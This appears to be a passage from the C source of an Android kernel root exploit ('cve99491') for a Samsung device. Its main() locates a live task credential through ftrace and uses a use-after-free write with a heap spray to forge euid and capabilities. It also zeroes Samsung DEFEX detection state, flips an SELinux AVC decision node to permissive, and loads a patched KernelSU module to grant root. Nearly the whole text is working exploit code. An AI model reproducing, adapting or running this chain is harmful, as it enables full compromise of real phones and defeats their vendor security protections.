        "  discovery, direct vals[] credential patch, AVC-setenforce grant,\n"
        "  patched kernelsu.ko load, ksud install and GRANT_ROOT.\n"
        "  Needs /data/local/tmp/ksu-dzj3.ko and the DZJ3 symbol table\n"
        "  (default /data/local/tmp/all_syms_dzj3.txt, --syms overrides).\n",
        p);
}

/* Print the authoritative userspace view of a task's ids and caps. */
static void show_proc_status(pid_t p, const char *tag) {
    char path[64], b[8192];
    int f, n;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)p);
    f = open(path, O_RDONLY);
    if (f < 0) {
        printf("[status] %s pid=%d unreadable\n", tag, (int)p);
        return;
    }
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return;
    b[n] = 0;
    for (char *ln = strtok(b, "\n"); ln; ln = strtok(NULL, "\n"))
        if (!strncmp(ln, "Uid:", 4) || !strncmp(ln, "Gid:", 4) ||
            !strncmp(ln, "CapEff:", 7))
            printf("[status] %s pid=%d %s\n", tag, (int)p, ln);
    (void)fsync(1);
}

int main(int argc, char **argv) {
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();

    setvbuf(stdout, NULL, _IONBF, 0);
    if (getenv("MUTE_PROBE")) {
        mute_probe_mode();
        return 0;
    }

    long spray_n = 4096, spread_ms = 300;
    int cpu = 0;
    const char *syms = "/data/local/tmp/all_syms_dzj3.txt";

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--spray") && i + 1 < argc)
            spray_n = atol(argv[++i]);
        else if (!strcmp(argv[i], "--spread") && i + 2 < argc) {
            spray_n = atol(argv[++i]);
            spread_ms = atol(argv[++i]);
        } else if (!strcmp(argv[i], "--cpu") && i + 1 < argc)
            cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--syms") && i + 1 < argc)
            syms = argv[++i];
        else {
            usage(argv[0]);
            return 2;
        }
    }

    printf("[*] spray=%ld spread=%ldms\n", spray_n, spread_ms);

    /* Bare single-shot mode: no child, no cred discovery, no wait loop.
     * The caller already knows the target address (root-side cap_capable
     * kprobe), so this fires exactly one store and exits.  Keeps the
     * measurement free of moving parts: one store, one breadcrumb. */
    if (getenv("TARGET_ONLY")) {
        unsigned long long t = strtoull(getenv("TARGET_ONLY"), NULL, 0);
        int syn = getenv("SYN_ZERO") != NULL;
        int rc;

        printf("[*] TARGET_ONLY=%#llx spray=%ld spread=%ldms syn=%d\n",
               t, spray_n, spread_ms, syn);
        wb_mark("target-only-start");
        rc = syn ? direct_uaf_write_syn(t, spray_n, spread_ms)
                 : direct_uaf_write(t, spray_n, spread_ms);
        printf("[%c] fired once at %#llx (rc=%d)\n", rc < 0 ? '-' : '+', t, rc);
        wb_mark("target-only-done");
        return rc < 0 ? 3 : 0;
    }

    /* Coordination/proof files are recreated per run; a stale go.flag
     * would let the child leave its wait loop early. */
    unlink("/data/local/tmp/go.flag");
    unlink("/data/local/tmp/ksu.cfg");
    unlink("/data/local/tmp/cve99491.out");
    unlink("/data/local/tmp/cve99491.exec.out");
    unlink("/data/local/tmp/cve99491.sh.out");
    unlink("/data/local/tmp/cve99491.ksu.out");
    /* The final stage runs with fsuid 0 after the credential patch and
     * cannot create files in this 0771 directory (other has x only).
     * Pre-create the proof files world-writable so its opens keep
     * working past the fsuid change. */
    {
        static const char *logs[] = {
            "/data/local/tmp/cve99491.out",
            "/data/local/tmp/cve99491.exec.out",
            "/data/local/tmp/cve99491.sh.out",
            "/data/local/tmp/cve99491.ksu.out",
        };

        for (unsigned i = 0; i < sizeof(logs) / sizeof(logs[0]); i++) {
            int lf = open(logs[i], O_CREAT | O_WRONLY, 0666);

            if (lf >= 0) {
                fchmod(lf, 0666);
                close(lf);
            }
        }
    }

    {
        cpu_set_t set;

        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
    }

    /* 1. KASLR: DZJ3 has no CVE-2026-98499 ToolSerial OOB function, so
     *    slide is derived later from the tracefs cred call_site (which is
     *    a full runtime kernel address).  Initialised to 0 here. */
    unsigned long long slide = 0;
    printf("[*] KASLR: deferred to tracefs cred call_site\n");

    /* 2. Trace window: the world-writable kmem/rss_stat trigger enables
     *    kmem_cache_alloc/kmalloc for the shell; the child's exec then
     *    exposes its committed cred and SELinux blob in the raw ring. */
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] trace prepare failed\n");
        return 1;
    }
    if (spray_setup() < 0)
        return 1;

    /* Self-target mode: attack a credential we just created ourselves.
     *
     * Every wedge so far came from firing at an address that was not the
     * live cred of any task -- a trace record whose slot had already been
     * recycled.  Two facts make that avoidable:
     *
     *   1. setresuid() to unchanged ids does NOT allocate a cred at all,
     *      which is why the first version of this mode saw an empty ring.
     *   2. fork() *does*: copy_creds() -> prepare_creds() allocates in the
     *      PARENT's context, and that cred is installed on the child.  It
     *      stays live for as long as the child lives.
     *
     * So: fork a child that only blocks on a pipe (never exec, never touch
     * ids), capture the single 0xb0 cred_jar allocation tagged with our
     * own pid, and patch THAT.  Exactly one candidate is expected; more
     * than one means the window caught something else and we refuse.
     *
     * Refuses to run as root: under `su` the ids are already 0, which is
     * the false positive that burned us once. */
    if (getenv("SELF_TARGET")) {
        unsigned char *sb;
        unsigned long long cands[8], self = 0, off = 0x10;
        int nc = 0, rc, pfd[2] = { -1, -1 };
        uid_t u0 = getuid(), e0 = geteuid();
        pid_t me = getpid(), kid = -1;

        if (getenv("CAPS_ORACLE"))
            off = 0x36;
        if (getenv("CRED_OFF"))
            off = strtoull(getenv("CRED_OFF"), NULL, 0);
        printf("[*] SELF pid=%d uid=%u euid=%u off=%#llx\n",
               (int)me, (unsigned)u0, (unsigned)e0, off);
        (void)fsync(1);
        if (e0 == 0) {
            fprintf(stderr, "[-] SELF: running as root, oracle would be a "
                            "false positive -- refusing\n");
            wb_mark("self-root-refused");
            return 2;
        }
        if (pipe(pfd) != 0) {
            perror("pipe");
            return 1;
        }
        sb = malloc(TRACE_BUF_BYTES);
        if (!sb)
            return 1;
        wb_mark("self-start");
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        kid = fork();
        if (kid == 0) {
            char c;

            close(pfd[1]);
            /* Child: stay alive, touch nothing.  Its cred is the one
             * copy_creds() just allocated in the parent's context. */
            while (read(pfd[0], &c, 1) < 0 && errno == EINTR)
                ;
            _exit(0);
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        if (kid < 0) {
            perror("fork");
            free(sb);
            return 1;
        }
        printf("[*] SELF kid=%d\n", (int)kid);
        (void)fsync(1);
        show_proc_status(kid, "before");
        /* The task may migrate between the window and the read even with
         * affinity set, so sweep every CPU for records of our own pid. */
        for (int c = 0; c < 8; c++) {
            long n = trace_read_cpu(c, sb, TRACE_BUF_BYTES);

            if (n <= 0)
                continue;
            (void)trace_cred_ptr(sb, (size_t)n, (int)me);
            printf("[*] self cpu%d bytes=%ld pairs=%d npts=%d reqhit=%d\n",
                   c, n, g_npairs, g_tr_npts, g_tr_reqhit);
            for (int k = 0; k < g_npairs && nc < 8; k++) {
                cands[nc] = g_pair_cred[k];
                printf("[*] self cand[%d]=%#llx paired cpu%d\n", nc,
                       cands[nc], c);
                nc++;
            }
            for (int k = 0; k < g_tr_npts && nc < 8; k++) {
                int dup = 0;

                for (int j = 0; j < nc; j++)
                    if (cands[j] == g_tr_ptrs[k])
                        dup = 1;
                if (!dup) {
                    cands[nc] = g_tr_ptrs[k];
                    printf("[*] self cand[%d]=%#llx bare cpu%d\n", nc,
                           cands[nc], c);
                    nc++;
                }
            }
        }
        free(sb);
        /* Zero-risk calibration: aim the identical UAF+spray at
         * core_pattern, a dedicated 256-byte .data buffer that the shell
         * can read back through /proc.  If the switch word lands there the
         * whole primitive (free -> reclaim -> gate -> store) is proven in
         * this exact configuration, and a miss costs nothing. */
        /* Zero-risk self-verifying calibration.  init_uts_ns.name.nodename
         * is a plain .data buffer that this process can read back through
         * uname() with no privileges at all.  If the store lands, nodename
         * starts with the low byte of the switch word (0x05); if it misses
         * nothing observable happens.  This separates "the store never
         * executed" (reclaim miss) from "the store landed but at the wrong
         * address" -- the one ambiguity that has been blocking us. */
        if (getenv("CALIB_UTS")) {
            unsigned long long base = 0xffffffc00a3e1cb8ULL, slide = 0, t;
            struct utsname u0, u1;

            if (g_cred_site_full > CRED_SITE_LINK)
                slide = g_cred_site_full - CRED_SITE_LINK;
            if (!slide) {
                fprintf(stderr, "[-] CALIB_UTS: no slide from trace site, "
                                "refusing\n");
                wb_mark("uts-noslide");
                (void)!write(pfd[1], "x", 1);
                return 2;
            }
            t = base + slide + 0x41;
            uname(&u0);
            printf("[*] uts slide=%#llx target=%#llx before=\"%s\"\n",
                   slide, t, u0.nodename);
            (void)fsync(1);
            wb_mark("uts-fire");
            rc = direct_uaf_write(t, spray_n, spread_ms);
            wb_mark("uts-fired");
            uname(&u1);
            printf("[uts] rc=%d after=\"%.16s\" bytes=", rc, u1.nodename);
            for (int i = 0; i < 8; i++)
                printf("%02x ", (unsigned char)u1.nodename[i]);
            printf("\n");
            (void)fsync(1);
            (void)!write(pfd[1], "x", 1);
            wb_mark("uts-done");
            return 0;
        }
        if (getenv("CALIB_CORE")) {
            unsigned long long t = 0xffffffc00a312ff8ULL;

            if (g_cred_site_full > CRED_SITE_LINK)
                t += g_cred_site_full - CRED_SITE_LINK;
            printf("[*] calib site=%#llx slide=%#llx target=%#llx\n",
                   g_cred_site_full, t - 0xffffffc00a312ff8ULL, t);
            (void)fsync(1);
            wb_mark("calib-fire");
            rc = direct_uaf_write(t, spray_n, spread_ms);
            wb_mark("calib-fired");
            {
                char b[32];
                int f = open("/proc/sys/kernel/core_pattern", O_RDONLY);
                int n = -1;

                if (f >= 0) {
                    n = (int)read(f, b, sizeof(b) - 1);
                    close(f);
                }
                if (n < 0)
                    n = 0;
                b[n] = 0;
                printf("[calib] rc=%d bytes=", rc);
                for (int i = 0; i < n; i++)
                    printf("%02x ", (unsigned char)b[i]);
                printf("\n");
            }
            (void)fsync(1);
            (void)!write(pfd[1], "x", 1);
            wb_mark("calib-done");
            return 0;
        }
        if (!nc) {
            fprintf(stderr, "[-] SELF: fork cred never appeared in the ring "
                            "-- refusing to fire\n");
            wb_mark("self-nocred");
            (void)!write(pfd[1], "x", 1);
            return 2;
        }
        if (nc > 1 && !getenv("SELF_ALLOW_MULTI")) {
            fprintf(stderr, "[-] SELF: %d candidates, ambiguous -- refusing "
                            "to fire (set SELF_ALLOW_MULTI=1 to override)\n",
                    nc);
            wb_mark("self-ambiguous");
            (void)!write(pfd[1], "x", 1);
            return 2;
        }
        self = cands[nc - 1];
        printf("[*] self cred=%#llx fire at %#llx slide=%#llx\n", self,
               self + off,
               g_cred_site_full > CRED_SITE_LINK
                   ? g_cred_site_full - CRED_SITE_LINK : 0ULL);
        (void)fsync(1);
        wb_mark("self-fire");
        rc = direct_uaf_write(self + off, spray_n, spread_ms);
        wb_mark("self-fired");
        printf("[%c] fire rc=%d\n", rc < 0 ? '-' : '+', rc);
        (void)fsync(1);
        usleep(50000);
        show_proc_status(kid, "after");
        (void)!write(pfd[1], "x", 1);
        wb_mark("self-done");
        (void)fsync(1);
        return 0;
    }

    unsigned char *raw = malloc(TRACE_BUF_BYTES);

    if (!raw) {
        fprintf(stderr, "[-] trace buffer alloc failed\n");
        return 1;
    }

    /* 3. Spawn the wait child and capture its exec cred.  The first
     *    allocation of the window is the committed exec cred; a window
     *    with fewer than two cred/blob pairs never contained it. */
    unsigned long long R = 0;
    pid_t child = -1;
    int go = -1, st = -1;

    for (int i = 0; i < 96 && !R; i++) {
        int g = -1, s = -1;
        int hello_ok = 0;
        pid_t c = spawn_wait_child(cpu, &g, &s);

        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        /* The child writes CHILD_HELLO after execve completes, i.e. after
         * prepare_creds allocated and commit_creds installed the live
         * cred.  Waiting for it instead of a fixed sleep puts that
         * allocation in every trace window even under load. */
        {
            uint32_t h = 0;
            int hn = read_full(s, &h, sizeof(h));

            hello_ok = hn == 0 && h == CHILD_HELLO;
            if (!hello_ok)
                printf("[-] child %d exec handshake failed (n=%d)\n",
                       (int)c, hn);
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);

        if (n > 0 && getenv("CRED_RAWDUMP")) {
            /* Keep the exact bytes the parser saw so the record layout can
             * be checked offline against an authoritative commit_creds
             * address instead of guessed at. */
            char dp[96];

            snprintf(dp, sizeof(dp), "/data/local/tmp/wb/cred_raw_%d.bin", i);
            int df = open(dp, O_WRONLY | O_CREAT | O_TRUNC, 0666);

            if (df >= 0) {
                (void)!write(df, raw, (size_t)n);
                close(df);
            }
        }
        if (n > 0) {
            (void)trace_cred_ptr(raw, n, (int)c);
            printf("[*] trace pairs=%d\n", g_npairs);
            /* DZJ3 (6.1) yields exactly one cred/blob pair per exec
             * window (5.15 yielded two); one pair is sufficient. */
            if (hello_ok && g_npairs >= 1) {
                R = g_pair_cred[0];
                child = c;
                go = g;
                st = s;
            }
        }
    }
    free(raw);
    /* Diagnostic only: keep ftrace on into the UAF window so an external
     * kprobe can observe whether the pad report still reaches input_event. */
    if (getenv("KPROBE_WATCH"))
        trace_wr(TR_PATH "/tracing_on", "1");
    if (!R) {
        fprintf(stderr, "[-] no reachable child cred\n");
        return 1;
    }
    printf("[+] child %d cred = %#llx (direct vals path)\n", (int)child, R);

    /* Derive KASLR slide from the full runtime call_site of the cred we
     * just found.  This replaces the 98499 ToolSerial OOB leak. */
    if (g_cred_site_full > CRED_SITE_LINK)
        slide = g_cred_site_full - CRED_SITE_LINK;
    printf("[+] KASLR slide from tracefs cred site = %#llx (site=%#llx)\n",
           slide, g_cred_site_full);
    if (slide == 0 || slide > 0x4000000) {
        fprintf(stderr, "[-] implausible slide, KSU stage will be skipped\n");
    }

    /* --- DEFEX bypass (part 1), ported from cve-2026 v3.24 (s9380_poc) ---
     * MUST run BEFORE the euid/caps oracle writes below.  Samsung DEFEX
     * re-checks a task's cred against creds_fast_hash[pid] whenever cred
     * changes; a forged euid with a populated hash slot is detected and
     * the kernel kills the process (our repeated reboots).  The s9380_poc
     * log order is: clear hash -> clear features -> write euid -> kill.
     * The hash slot index is pid*8 (verified by disassembly of
     * task_defex_enforce at 0xffffffc008715288: `add x8,x8,x25,lsl #3`,
     * with a pid<=32768 direct-array path).  Clearing the slot makes the
     * check take the NULL -> no-violation branch at 0xffffffc0087152fc.
     * feature word = global_features_status @0xffffffc00976dbcc.
     * These two writes do not depend on which cred candidate wins the
     * oracle, so they are safe to issue here with the trace-derived R.
     * Securebits (R+0x24) stays after the oracle, using the confirmed live R.
     */
    if (getenv("DEFEX_BYPASS")) {
        unsigned long long sl = slide;
        unsigned long long h = CREDS_FAST_HASH_STATIC + sl
                             + (unsigned long long)(child > 0 ? child : 0) * 8ULL;
        unsigned long long fs = DEFEX_FEATURES_STATIC + sl;

        if (!sl) {
            fprintf(stderr, "[-] DEFEX: no slide, refusing zero writes\n");
            (void)!write(go, "S", 1);
            return 2;
        }
        printf("[*] DEFEX(pre): slide=%#llx hash[victim=%d]=%#llx features=%#llx\n",
               sl, child, h, fs);
        (void)fsync(1);

        wb_mark("defex-hash-fire");
        if (direct_uaf_write_syn(h, spray_n, spread_ms) < 0)
            fprintf(stderr, "[-] DEFEX: hash zero write failed\n");
        wb_mark("defex-hash-fired");
        spray_drain();

        wb_mark("defex-feat-fire");
        if (direct_uaf_write_syn(fs, spray_n, spread_ms) < 0)
            fprintf(stderr, "[-] DEFEX: features zero write failed\n");
        wb_mark("defex-feat-fired");
        spray_drain();

        printf("[+] DEFEX(pre): hash + features cleared before cred writes\n");
        (void)fsync(1);
    }

    /* 4. Locate the live cred with a userspace oracle: a direct vals
     *    store at cred+0x10 leaves sgid = 0x000e0005 and euid = 0,
     *    which the child reports through the status pipe. */
    unsigned long long cand[12], live = 0, forced = 0;
    int nc = 0;

    /* Diagnostic hook: park here until an external (root) observer drops
     * the authoritative cred address -- taken from a commit_creds kprobe
     * -- into /data/local/tmp/wb/force.txt.  Testing that address
     * separately separates "address discovery is wrong" from "the write
     * primitive did not land", which the euid oracle alone conflates. */
    if (getenv("FORCE_WAIT")) {
        const char *ws = getenv("FORCE_WAIT_SEC");
        int loops = ws ? atoi(ws) * 10 : 900;

        printf("[*] child %d held for external address\n", (int)child);
        for (int i = 0; i < loops; i++) {
            int ff = open("/data/local/tmp/wb/force.txt", O_RDONLY);

            if (ff >= 0) {
                char fb[64];
                int fl = (int)read(ff, fb, sizeof(fb) - 1);

                close(ff);
                if (fl > 0) {
                    fb[fl] = 0;
                    forced = strtoull(fb, NULL, 0);
                    unlink("/data/local/tmp/wb/force.txt");
                }
                if (forced)
                    break;
            }
            usleep(100000);
        }
        printf("[*] forced addr = %#llx\n", forced);
        wb_mark("forced");
        /* NEVER fall back to a trace-derived address in ONE_SHOT mode: by
         * the time this runs that slot has usually been recycled, so the
         * store lands inside an unrelated live object and wedges the
         * kernel (observed 2026-12-03 02:01).  No address, no fire. */
        if (!forced && getenv("ONE_SHOT")) {
            fprintf(stderr, "[-] ONE_SHOT: no external address, refusing to fire\n");
            (void)!write(go, "S", 1);
            return 2;
        }
    }
    if (forced)
        cand[nc++] = forced;
    /* ONE_SHOT: trust the externally supplied address only, and fire the
     * write primitive exactly once.  Repeated fires each open a fresh UAF
     * window; if one of them wedges the kernel the rest of the run is
     * lost, so this keeps the blast radius to a single store. */
    if (!getenv("ONE_SHOT")) {
        for (int k = 0; k < g_npairs && nc < 12; k++)
            cand[nc++] = g_pair_cred[k];
        for (int k = 0; k < g_tr_npts && nc < 12; k++) {
            int dup = 0;

            for (int j = 0; j < nc; j++)
                if (cand[j] == g_tr_ptrs[k])
                    dup = 1;
            if (!dup)
                cand[nc++] = g_tr_ptrs[k];
        }
    }
    if (!nc) {
        /* A trace-derived R is the classic dead slot: by fire time the
         * object has been recycled and the store lands inside whatever
         * took its place (three hard wedges, 2026-12-02/03).  One-shot
         * runs must never fall back to it. */
        if (getenv("ONE_SHOT")) {
            fprintf(stderr, "[-] ONE_SHOT: no verified candidate, refusing "
                            "to fire\n");
            (void)!write(go, "S", 1);
            return 2;
        }
        cand[nc++] = R;
    }
    printf("[*] probing %d cred candidates (first=%#llx)\n", nc, cand[0]);
    for (int k = 0; k < nc; k++)
        printf("[*] cand[%d]=%#llx\n", k, cand[k]);
    for (int k = 0; k < nc && !live; k++) {
        /* The exec cred is the first allocation in the window; give it
         * more attempts than the aliases. */
        int tries = getenv("ONE_SHOT") ? 1 : (k == 0 ? 4 : 2);

        for (int t = 0; t < tries && !live; t++) {
            uint32_t eu = 0xffffffffu;

            /* CAPS_ORACLE is the safe variant on vendor kernels: it writes
             * cred+0x36 (low dword of cap_effective) whose fixed word
             * yields CapEff=0x0005000e, and reads that back from the
             * child's /proc/self/status.  uid/euid are never touched, so
             * no "uid 0 without setuid" guard can fire. */
            int caps_oracle = getenv("CAPS_ORACLE") != NULL;
            int fsuid_oracle = getenv("FSUID_ORACLE") != NULL;
            unsigned long long wr_off = caps_oracle ? 0x36
                                     : fsuid_oracle ? 0x18 : 0x10;
            {
                const char *co = getenv("CRED_OFF");

                if (co)
                    wr_off = strtoull(co, NULL, 0);
            }
            unsigned long long wr_target = cand[k] + wr_off;
            wb_mark("fire");
            if (direct_uaf_write(wr_target, spray_n, spread_ms) < 0)
                continue;
            wb_mark("fired");
            spray_drain();
            const char cmd = caps_oracle ? 'C' : (fsuid_oracle ? 'F' : 'E');
            if (write(go, &cmd, 1) != 1)
                break;
            if (caps_oracle) {
                uint64_t cb[2] = { 0, 0 };

                if (read_full(st, cb, sizeof(cb)) != 0)
                    break;
                printf("[*] cand %d/%d try %d capeff=%#llx capbnd=%#llx\n",
                       k + 1, nc, t + 1, (unsigned long long)cb[0],
                       (unsigned long long)cb[1]);
                if (cb[0] != 0)
                    live = cand[k];
            } else {
                if (read_full(st, &eu, sizeof(eu)) != 0)
                    break;
                printf("[*] cand %d/%d try %d %s=%u\n", k + 1, nc, t + 1,
                       fsuid_oracle ? "fsuid" : "euid", eu);
                if (eu == 0)
                    live = cand[k];
            }
        }
    }
    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\n", nc);
        return 1;
    }
    R = live;
    printf("[+] live cred %#llx via %s oracle\n", R,
           getenv("CAPS_ORACLE") ? "caps" : "euid");

    /* --- DEFEX bypass (part 2): securebits on the CONFIRMED live cred ---
     * hash + features were already cleared before the oracle writes above.
     * securebits (SECURE_NOROOT off) must target the winning live R, so it
     * issues here after R = live is final. */
    if (getenv("DEFEX_BYPASS")) {
        wb_mark("defex-secb-fire");
        if (direct_uaf_write_syn(R + CRED_SECUREBITS_OFF, spray_n, spread_ms) < 0)
            fprintf(stderr, "[-] DEFEX: securebits zero write failed\n");
        wb_mark("defex-secb-fired");
        spray_drain();

        printf("[+] DEFEX(post): securebits cleared on live cred %#llx\n", R);
        (void)fsync(1);

        if (getenv("STOP_AFTER_DEFEX")) {
            printf("[+] STOP_AFTER_DEFEX: detectors cleared, stopping.\n");
            (void)!write(go, "S", 1);
            spray_release();
            return 0;
        }
    }

    /* Calibration-mode stop: core write primitive (euid=0) is proven.
     * Avoid the higher-risk AVC-node writes / KSU load until explicitly
     * authorised.  Tell the wait child to exit so no orphan is left. */
    if (getenv("STOP_AFTER_EUID")) {
        printf("[+] STOP_AFTER_EUID: core primitive verified, stopping.\n");
        (void)!write(go, "S", 1);
        spray_release();
        return 0;
    }

    /* 5. Capabilities: two overlapping stores pin the bits finit_module
     *    (CAP_SYS_MODULE), the enforce write (CAP_MAC_ADMIN) and the
     *    /data/adb opens (CAP_DAC_OVERRIDE) need; a third store keeps
     *    them in cap_bset for exec'd ksud children.  Each store is an
     *    independent UAF fire, so the loop reads eff/bnd back from the
     *    child's /proc/self/status and re-fires only the missing parts.
     *    W3 runs last: its code word is what leaves cap_bset = 0xe. */
    uint64_t caps[2] = { 0, 0 };
    int caps_ok = 0;
    const uint64_t cap_need = (1ULL << 1) | (1ULL << 16) |
                              (1ULL << 33) | (1ULL << 34);

    /* Ask first: if the child already holds the required effective
     * capabilities (common when the stored euid already lifted it into a
     * privileged domain), skip the store rounds entirely. */
    if (write(go, "C", 1) == 1 && read_full(st, caps, sizeof(caps)) == 0 &&
        (caps[0] & cap_need) == cap_need) {
        caps_ok = 1;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx (already sufficient)\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1]);
    }

    for (int round = 0; round < 8 && !caps_ok; round++) {
        int fired_w2 = 0;

        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL) {
            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);
            spray_drain();
            fired_w2 = 1;
        }
        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||
            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {
            (void)direct_uaf_write(R + 0x3e, spray_n, spread_ms);
            spray_drain();
        }
        caps[0] = caps[1] = 0;
        if (write(go, "C", 1) != 1 || read_full(st, caps, sizeof(caps)) != 0)
            break;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1]);
        /* Per-bit test: a domain that is already privileged (e.g. ksu:s0
         * after the euid store) reports a superset such as 0x1ffffffffff,
         * which an equality test would wrongly reject. */
        if ((caps[0] & cap_need) == cap_need)
            caps_ok = 1;
    }
    if (!caps_ok) {
        fprintf(stderr, "[-] caps incomplete (eff=%#llx bnd=%#llx)\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        return 1;
    }
    printf("[+] caps verified eff=%#llx bnd=%#llx\n",
           (unsigned long long)caps[0], (unsigned long long)caps[1]);

    if (getenv("STOP_AFTER_CAPS")) {
        printf("[+] STOP_AFTER_CAPS: caps verified, stopping.\n");
        (void)!write(go, "S", 1);
        spray_release();
        return 0;
    }

    /* 6. Hand the KSU stage its slide and symbol path; the command pipe
     *    is dead after the domain move, so it is a file. */
    {
        int kf = open("/data/local/tmp/ksu.cfg",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (kf >= 0) {
            char kb[320];
            int kn = snprintf(kb, sizeof kb, "inline %#llx %s\n", slide,
                              syms);

            (void)!write(kf, kb, (size_t)kn);
            close(kf);
        }
    }

    /* 7. AVC grant: fsuid 0 lets the child open the root-owned enforce
     *    file through the owner DAC bits; its denied write allocates the
     *    security:setenforce decision node.  AVD_FLAGS_PERMISSIVE
     *    (node+28) makes avc_denied() return 0 for that cached decision,
     *    so the child's own setenforce store is allowed and no
     *    selinux_state memory is touched. */
    int avc_ok = 0;

    if (ksu_preprepare_module(slide, syms) != 0)
        printf("[-] module pre-patch failed\n");
    (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);
    spray_drain();
    for (int round = 0; round < 4 && !avc_ok; round++) {
        struct {
            uint64_t node;
            uint32_t open_ok;
            uint32_t oerr;
            uint32_t fsuid;
        } rb = { 0, 0, 0, 0 };
        uint32_t enf = 0xffffffffu;

        if (write(go, "B", 1) != 1)
            break;
        if (read_full(st, &rb, sizeof(rb)) != 0)
            break;
        printf("[*] avc: round %d open=%u errno=%u fsuid=%u node=%#llx\n",
               round + 1, rb.open_ok, rb.oerr, rb.fsuid,
               (unsigned long long)rb.node);
        if (!rb.open_ok) {
            (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);
            spray_drain();
            continue;
        }
        if (!rb.node) {
            printf("[-] avc: no node address\n");
            break;
        }
        for (int t = 0; t < 4 && !avc_ok; t++) {
            (void)direct_uaf_write(rb.node + 28, spray_n, spread_ms);
            spray_drain();
            if (write(go, "R", 1) != 1)
                break;
            if (read_full(st, &enf, sizeof(enf)) != 0)
                break;
            printf("[*] avc: flags retry %d enforce=%u\n", t + 1, enf);
            if (enf == 0)
                avc_ok = 1;
        }
        if (!avc_ok)
            break;
    }
    if (!avc_ok) {
        fprintf(stderr, "[-] avc: setenforce grant failed\n");
        return 1;
    }
    printf("[+] avc: shell setenforce granted\n");

    if (getenv("STOP_AFTER_AVC")) {
        printf("[+] STOP_AFTER_AVC: avc grant verified, stopping.\n");
        (void)!write(go, "S", 1);
        spray_release();
        return 0;
    }

    /* 8. Release the child: it was blocked in read(3) with the shell
     *    domain checked at syscall entry, so this byte is delivered
     *    regardless of later changes.  go.flag then lets it run the KSU
     *    stage. */
    printf("[*] releasing child (flag-gated)\n");
    (void)!write(go, "X", 1);
    {
        int gg = open("/data/local/tmp/go.flag",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (gg >= 0) {
            (void)!write(gg, "1", 1);
            close(gg);
        }
    }

    /* 9. The child loads the pre-patched module inside the permissive
     *    window, restores Enforcing, installs ksud and grants root. */
    {
        long dl = now_ms() + 180000;

        while (now_ms() < dl) {
            int kf = open("/data/local/tmp/cve99491.ksu.out", O_RDONLY);

            if (kf >= 0) {
                char kb[4096];
                ssize_t kn = read(kf, kb, sizeof(kb) - 1);

                close(kf);
                if (kn > 0) {
                    kb[kn] = 0;
                    if (strstr(kb, "KSU_DONE"))
                        break;
                }
            }
            usleep(200000);
        }
        printf("[*] ksu stage finished\n");
    }
    usleep(2000000);
    {
        static const char *paths[] = {
            "/data/local/tmp/cve99491.ksu.out",
            "/data/local/tmp/cve99491.out",
            "/data/local/tmp/cve99491.exec.out",
            "/data/local/tmp/cve99491.sh.out"
        };

        for (int k = 0; k < 4; k++) {
            int pf = open(paths[k], O_RDONLY);

            if (pf < 0) {
                printf("[-] no %s\n", paths[k]);
                continue;
            }
            char pb[2048];
            ssize_t pn = read(pf, pb, sizeof(pb) - 1);

            close(pf);
            if (pn > 0) {
                pb[pn] = 0;
                printf("---- %s ----\n%s\n---------------------\n",
                       paths[k], pb);
            }
            unlink(paths[k]);
        }
        unlink("/data/local/tmp/go.flag");
    }
    {
        int status = 0;

        for (int w = 0; w < 30; w++) {
            pid_t r = waitpid(child, &status, WNOHANG);

            if (r == child) {
                printf("[+] child shell exited status=%#x\n", status);
                break;
            }
            usleep(100000);
        }
    }
    spray_release();
    printf("[+] done\n");
    return 0;
}
